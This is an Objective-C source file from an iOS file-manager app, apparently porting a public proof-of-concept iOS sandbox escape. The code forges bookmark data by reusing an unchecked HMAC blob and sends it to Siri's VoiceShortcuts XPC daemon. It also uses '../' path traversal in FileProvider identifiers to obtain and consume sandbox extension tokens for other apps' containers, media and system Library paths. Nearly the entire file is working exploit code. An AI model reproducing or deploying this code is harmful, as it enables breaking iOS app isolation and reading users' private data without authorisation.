//
//  WQHotdog.m
//  WQ Files
//
//  hotd0g by Simon Münch (lostfnm), https://github.com/lostfnm/hotd0g,
//  GPL-3.0-or-later. See WQHotdog.h for what the bug is.
//
//  Ported from the public proof of concept, trimmed to the one capability WQ
//  Files needs: turn a path into a consumed sandbox-extension handle. The
//  diagnostics, inode sweep and provider probing of the original are left out;
//  the bookmark surgery (the hard, byte-exact part) is kept faithfully.
//
//  Not tried on a device. worse_query stays the primary route in wq_grant;
//  this is only reached when worse_query refuses a path under a reachable root
//  (notably on iOS 27.3, where worse_query is patched and this is not).
//

#import "WQHotdog.h"
#import "WQAccess.h"           // wq_log
#import <dlfcn.h>
#import <dirent.h>
#import <string.h>
#import <sys/stat.h>
#import <libkern/OSByteOrder.h>

// Forward-declared only: we never build a FileProvider object, we read the
// wrapper the daemon returns by KVC, so the framework need not be linked.
@class FPSandboxingURLWrapper;

// The daemon's reply carries three arguments. A bare (id) reply block yields a
// misleading INTERRUPTED error, so the signature must match exactly.
@protocol WQHDVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

// NSXPCConnection's initializer and accessors are marked unavailable on iOS,
// though the class and its machinery are present. Calling them through this
// locally-declared protocol (which carries no availability) compiles and runs,
// the way the original reaches them dynamically.
@protocol WQHDXPCConnection <NSObject>
- (instancetype)initWithMachServiceName:(NSString *)name options:(NSUInteger)options;
@property (readwrite, retain) NSXPCInterface *remoteObjectInterface;
- (id)remoteObjectProxyWithErrorHandler:(void (^)(NSError *error))handler;
- (void)resume;
@end

// NSFileProviderManager, reached dynamically (FileProvider is dlopen'd, not
// linked). getDomains and managerForDomain: are class methods, called on the
// Class through this instance-method declaration the way the XPC trick above
// works. Used to find a carrier when iCloud Drive is off: the "On My iPhone"
// (LocalStorage) domain is a FileProvider too, and its root URL bookmarks to a
// FileProvider identifier just like iCloud Drive's.
@protocol WQHDFileProvider <NSObject>
- (void)getDomainsWithCompletionHandler:(void (^)(NSArray *domains, NSError *error))completion;
- (id)managerForDomain:(id)domain;
- (void)getUserVisibleURLForItemIdentifier:(NSString *)identifier
                         completionHandler:(void (^)(NSURL *url, NSError *error))completion;
@end

#pragma mark - sandbox extension primitives (resolved like worse_query does)

static int64_t wq_hd_consume(const char *token)
{
    typedef int64_t (*consume_fn)(const char *);
    static consume_fn consume;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ consume = (consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return consume ? consume(token) : -1;
}

#pragma mark - connection

static id gConnection;            // NSXPCConnection
static id<WQHDVoiceShortcuts> gProxy;
static dispatch_once_t gConnectOnce;
static BOOL gConnectOK;

static void wq_hd_load_frameworks(void)
{
    // So the daemon's real VCVoiceShortcutManagerXPCInterface protocol is
    // defined in this process and the wire signature can't be ours to get
    // wrong. Failures are harmless: the local declaration above is the fallback.
    static const char *const frameworks[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(frameworks) / sizeof(frameworks[0]); i++)
        (void)dlopen(frameworks[i], RTLD_NOW | RTLD_LOCAL);
}

static void wq_hd_connect(void)
{
    dispatch_once(&gConnectOnce, ^{
        wq_hd_load_frameworks();
        Class cls = NSClassFromString(@"NSXPCConnection");
        id<WQHDXPCConnection> conn = [(id<WQHDXPCConnection>)[cls alloc]
            initWithMachServiceName:@"com.apple.siri.VoiceShortcuts.xpc" options:0];
        if (!conn) {
            wq_log(@"hotdog: could not open com.apple.siri.VoiceShortcuts.xpc");
            return;
        }
        Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
        conn.remoteObjectInterface = real
            ? [NSXPCInterface interfaceWithProtocol:real]
            : [NSXPCInterface interfaceWithProtocol:@protocol(WQHDVoiceShortcuts)];
        [conn resume];
        gConnection = conn;
        gProxy = (id<WQHDVoiceShortcuts>)[conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
            wq_log(@"hotdog: proxy error %@ %ld", e.domain, (long)e.code);
        }];
        gConnectOK = gProxy != nil;
        wq_log(@"hotdog: connected to VoiceShortcuts (%@ protocol)", real ? @"real" : @"local");
    });
}

// One synchronous resolveBookmarkData: round trip. Returns the scope token
// (the sandbox extension) and the path the daemon resolved to, or nil.
static NSData *wq_hd_resolve_bookmark(NSData *bookmark, NSString **outPath)
{
    if (outPath) *outPath = nil;
    if (!gProxy) return nil;
    __block NSData *scope = nil;
    __block NSString *path = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *wrapper, NSData *bm, NSError *error) {
        (void)bm;
        id w = (id)wrapper;
        if (w) {
            @try {
                scope = [w valueForKey:@"scope"];
                path = [[w valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                wq_log(@"hotdog: wrapper KVC failed: %@", ex.reason);
            }
        }
        if (error && !scope) wq_log(@"hotdog: resolve error %@ %ld", error.domain, (long)error.code);
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        wq_log(@"hotdog: resolveBookmarkData got no reply within 8s");
        return nil;
    }
    if (scope.length && outPath) *outPath = path;
    return scope.length ? scope : nil;
}

#pragma mark - bookmark blob surgery

// A bookmark (NSURL bookmark data) is a header, a body of length-typed records,
// and a table of contents mapping keys to record offsets. We read one key's
// record (the FileProvider identifier, key 0x2070) and rebuild the blob with
// that one record replaced, preserving every other record and the TOC chain.

static uint32_t wq_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t wq_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = wq_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = wq_bm_read32(bm, t + 12, &ok);
        uint32_t count = wq_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(bm, e, &ok);
            uint32_t o = wq_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

// Appends one record, 4-byte aligned, and returns its new offset (from hdr).
static uint32_t wq_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

// Re-emits the record at oldOff into body, following array records (0x0601)
// which hold child offsets, and substituting the one leaf we are replacing.
static uint32_t wq_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leaf, uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leaf)
        return wq_bm_append(body, leafType, leaf.bytes, (uint32_t)leaf.length);
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = wq_bm_read32(src, base, &ok);
    uint32_t type = wq_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = wq_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(wq_bm_emit(src, hdr, c, body, memo, leafOldOff, leaf, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = wq_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = wq_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

// Raw bytes of the record a TOC key points at. Nil when the key is absent.
static NSData *wq_bm_record(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = wq_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = wq_bm_read32(bm, base, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

// Full rebuild replacing ONE TOC key's record wholesale (new bytes and type).
static NSData *wq_bm_rebuild(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    BOOL ok = YES;
    uint32_t hdr = wq_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = wq_bm_key_offset(src, hdr, key);
    if (targetOff == UINT32_MAX) return nil;   // we only replace an existing key

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = wq_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = wq_bm_read32(src, t + 8, &ok), next = wq_bm_read32(src, t + 12, &ok);
        uint32_t count = wq_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = wq_bm_read32(src, e, &ok), o = wq_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];       // offset 0 reserved for the first-TOC pointer
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n = wq_bm_emit(src, hdr, o, body, memo, targetOff, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[kv[0], @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *out = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [out appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

#pragma mark - the carrier bookmark

// A real bookmark we can make (iCloud Drive's local root), plus the HMAC blob
// from its FileProvider identifier. The daemon never rechecks the blob, so we
// keep it verbatim and swap only the provider, domain and item around it.
// Bookmark a URL and, if the bookmark carries a FileProvider identifier
// (key 0x2070), lift the blob from it. `label` names it in the Log.
static BOOL wq_hd_carrier_from_url(NSURL *url, NSString *label, NSData **outBM, NSString **outBlob)
{
    BOOL scoped = [url startAccessingSecurityScopedResource];
    NSError *e = nil;
    NSData *b = [url bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&e];
    if (scoped) [url stopAccessingSecurityScopedResource];
    if (!b.length) {
        wq_log(@"hotdog: carrier %@: bookmark failed (%@ %ld)", label, e.domain, (long)e.code);
        return NO;
    }
    NSData *rec = wq_bm_record(b, 0x2070);
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSArray *parts = [fpid componentsSeparatedByString:@"/"];   // fp: / blob / provider / domain / item
    if (parts.count < 4) {
        wq_log(@"hotdog: carrier %@: bookmark has no FileProvider identifier", label);
        return NO;
    }
    *outBM = b;
    *outBlob = parts[1];
    wq_log(@"hotdog: carrier from %@ (provider %@)", label, parts[2]);
    return YES;
}

// Try one candidate path as a carrier.
static BOOL wq_hd_carrier_from(NSString *path, NSData **outBM, NSString **outBlob)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        wq_log(@"hotdog: carrier %@: not present (errno %d)", path.lastPathComponent, errno);
        return NO;
    }
    return wq_hd_carrier_from_url([NSURL fileURLWithPath:path], path.lastPathComponent, outBM, outBlob);
}

// One synchronous call that returns via a completion block, with a timeout.
static id wq_hd_await(NSTimeInterval timeout, void (^start)(void (^done)(id value)))
{
    __block id result = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    start(^(id value) { result = value; dispatch_semaphore_signal(sem); });
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return nil;
    return result;
}

// No iCloud Drive: look for any registered FileProvider domain ("On My iPhone"
// / LocalStorage is one even with iCloud off) and bookmark its root. Every step
// is logged so one device run shows what is available.
static BOOL wq_hd_carrier_from_fileprovider(NSData **outBM, NSString **outBlob)
{
    Class cls = NSClassFromString(@"NSFileProviderManager");
    if (!cls) { wq_log(@"hotdog: NSFileProviderManager unavailable"); return NO; }
    NSArray *domains = wq_hd_await(5, ^(void (^done)(id)) {
        [(id<WQHDFileProvider>)cls getDomainsWithCompletionHandler:^(NSArray *d, NSError *e) {
            if (e) wq_log(@"hotdog: getDomains error %@ %ld", e.domain, (long)e.code);
            done(d);
        }];
    });
    wq_log(@"hotdog: %lu FileProvider domain(s)", (unsigned long)domains.count);
    for (id domain in domains) {
        NSString *ident = [domain valueForKey:@"identifier"];
        NSString *name = [domain valueForKey:@"displayName"];
        wq_log(@"hotdog:   domain %@ (%@)", ident, name);
        id mgr = [(id<WQHDFileProvider>)cls managerForDomain:domain];
        if (!mgr) continue;
        NSURL *root = wq_hd_await(5, ^(void (^done)(id)) {
            [(id<WQHDFileProvider>)mgr getUserVisibleURLForItemIdentifier:@"NSFileProviderRootContainerItemIdentifier"
                                                       completionHandler:^(NSURL *u, NSError *e) {
                if (e) wq_log(@"hotdog:   %@: no root URL (%@ %ld)", ident, e.domain, (long)e.code);
                done(u);
            }];
        });
        if (root && wq_hd_carrier_from_url(root, name ?: ident, outBM, outBlob)) return YES;
    }
    return NO;
}

// A real bookmark we can make that is backed by a FileProvider, plus the HMAC
// blob from its identifier. The daemon never rechecks the blob, so we keep it
// verbatim and swap only the provider, domain and item around it. iCloud
// Drive's local root is the usual source; if it is off, any other provider
// folder under Mobile Documents will do just as well.
static BOOL wq_hd_carrier(NSData **outBM, NSString **outBlob)
{
    static NSData *bm;
    static NSString *blob;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *docs = @"/private/var/mobile/Library/Mobile Documents";
        NSData *b = nil;
        NSString *bl = nil;
        if (wq_hd_carrier_from([docs stringByAppendingPathComponent:@"com~apple~CloudDocs"], &b, &bl)) {
            bm = b; blob = bl; return;
        }
        // CloudDocs absent or empty: any other FileProvider container will do.
        NSArray<NSString *> *children = [[NSFileManager.defaultManager contentsOfDirectoryAtPath:docs error:NULL]
                                         sortedArrayUsingSelector:@selector(compare:)];
        for (NSString *child in children) {
            if ([child hasPrefix:@"."] || [child isEqualToString:@"com~apple~CloudDocs"]) continue;
            if (wq_hd_carrier_from([docs stringByAppendingPathComponent:child], &b, &bl)) {
                bm = b; blob = bl; return;
            }
        }
        // iCloud is off or empty (%lu entries): fall back to a FileProvider domain.
        wq_log(@"hotdog: no iCloud carrier (%lu entries under Mobile Documents); trying FileProvider domains",
               (unsigned long)children.count);
        if (wq_hd_carrier_from_fileprovider(&b, &bl)) { bm = b; blob = bl; return; }
        wq_log(@"hotdog: no carrier bookmark available on this device");
    });
    if (!bm) return NO;
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    return YES;
}

// Forge "fp:/<blob>/<provider>/<domain>/<item>", resolve it and consume the
// token. Returns the handle (>= 0) and the resolved path, or a negative code.
static int64_t wq_hd_resolve_item(NSString *provider, NSString *domain, NSString *item, NSString **outPath)
{
    if (outPath) *outPath = nil;
    NSData *carrier = nil;
    NSString *blob = nil;
    if (!wq_hd_carrier(&carrier, &blob)) return -4;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
    NSData *forged = wq_bm_rebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) return -4;
    NSString *resolved = nil;
    NSData *scope = wq_hd_resolve_bookmark(forged, &resolved);
    if (!scope.length) return -4;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = wq_hd_consume((const char *)z.bytes);
    if (handle < 0) return -5;
    if (outPath) *outPath = resolved;
    return handle;
}

#pragma mark - routes

static NSString *const kContainersRoot = @"/private/var/mobile/Containers";
static NSString *const kMediaRoot = @"/private/var/mobile/Media";
static NSString *const kLibraryRoot = @"/private/var/mobile/Library";
static NSString *const kPhotosProvider = @"com.apple.mobileslideshow.PhotosFileProvider";
static NSString *const kLocalStorageProvider = @"com.apple.FileProvider.LocalStorage";

static BOOL wq_hd_under(NSString *path, NSString *root)
{
    return [path isEqualToString:root] || [path hasPrefix:[root stringByAppendingString:@"/"]];
}

// PhotosFileProvider's own tree sits deep under the data volume; climbing out
// of it with "../" reaches Containers (4 levels) and Media (5, then into Media).
static NSString *wq_hd_photos_item(NSString *canonical)
{
    if (wq_hd_under(canonical, kMediaRoot)) {
        NSString *item = @"../../../../../Media";
        if (canonical.length > kMediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:kMediaRoot.length]];
        return item;
    }
    if ([canonical hasPrefix:[kContainersRoot stringByAppendingString:@"/"]])
        return [@"../../../../" stringByAppendingString:[canonical substringFromIndex:kContainersRoot.length + 1]];
    return nil;
}

// LocalStorage resolves fid=<inode>. The inode comes from lstat when the path's
// metadata is readable; otherwise we walk down from the data-volume home,
// granting each directory's inode so the next component can be listed.
static unsigned long long wq_hd_inode(NSString *path)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) return st.st_ino;

    NSArray<NSString *> *comps = path.pathComponents;
    unsigned long long curIno = 0;
    NSString *curPath = nil;
    for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
        if (![path hasPrefix:boot]) continue;
        for (unsigned long long i = 1; i <= 512; i++) {
            NSString *p = nil;
            int64_t h = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                           [NSString stringWithFormat:@"fid=%llu", i], &p);
            if (h >= 0 && [p isEqualToString:boot]) { curIno = i; curPath = boot; break; }
        }
        if (curPath) break;
    }
    if (!curPath) return 0;

    NSUInteger start = curPath.pathComponents.count;
    for (NSUInteger i = start; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *ignored = nil;
        if (wq_hd_resolve_item(kLocalStorageProvider, @"",
                               [NSString stringWithFormat:@"fid=%llu", curIno], &ignored) < 0) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
    }
    return curIno;
}

#pragma mark - public

BOOL wq_hotdog_supports(NSString *path)
{
    return wq_hd_under(path, kContainersRoot) || wq_hd_under(path, kMediaRoot) || wq_hd_under(path, kLibraryRoot);
}

BOOL wq_hotdog_available(void)
{
    wq_hd_connect();
    return gConnectOK;
}

int64_t wq_hotdog_token(NSString *path)
{
    NSString *canonical = [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
    if (!wq_hotdog_supports(canonical)) return -1;
    wq_hd_connect();
    if (!gConnectOK) return -2;

    NSString *resolved = nil;
    int64_t handle;
    if (wq_hd_under(canonical, kContainersRoot) || wq_hd_under(canonical, kMediaRoot)) {
        NSString *item = wq_hd_photos_item(canonical);
        if (!item) return -1;
        handle = wq_hd_resolve_item(kPhotosProvider, @"", item, &resolved);
    } else {
        unsigned long long ino = wq_hd_inode(canonical);
        if (!ino) return -3;
        handle = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                    [NSString stringWithFormat:@"fid=%llu", ino], &resolved);
    }
    if (handle >= 0)
        wq_log(@"hotdog: granted %@ (resolved %@)", canonical, resolved ?: @"?");
    return handle;
}
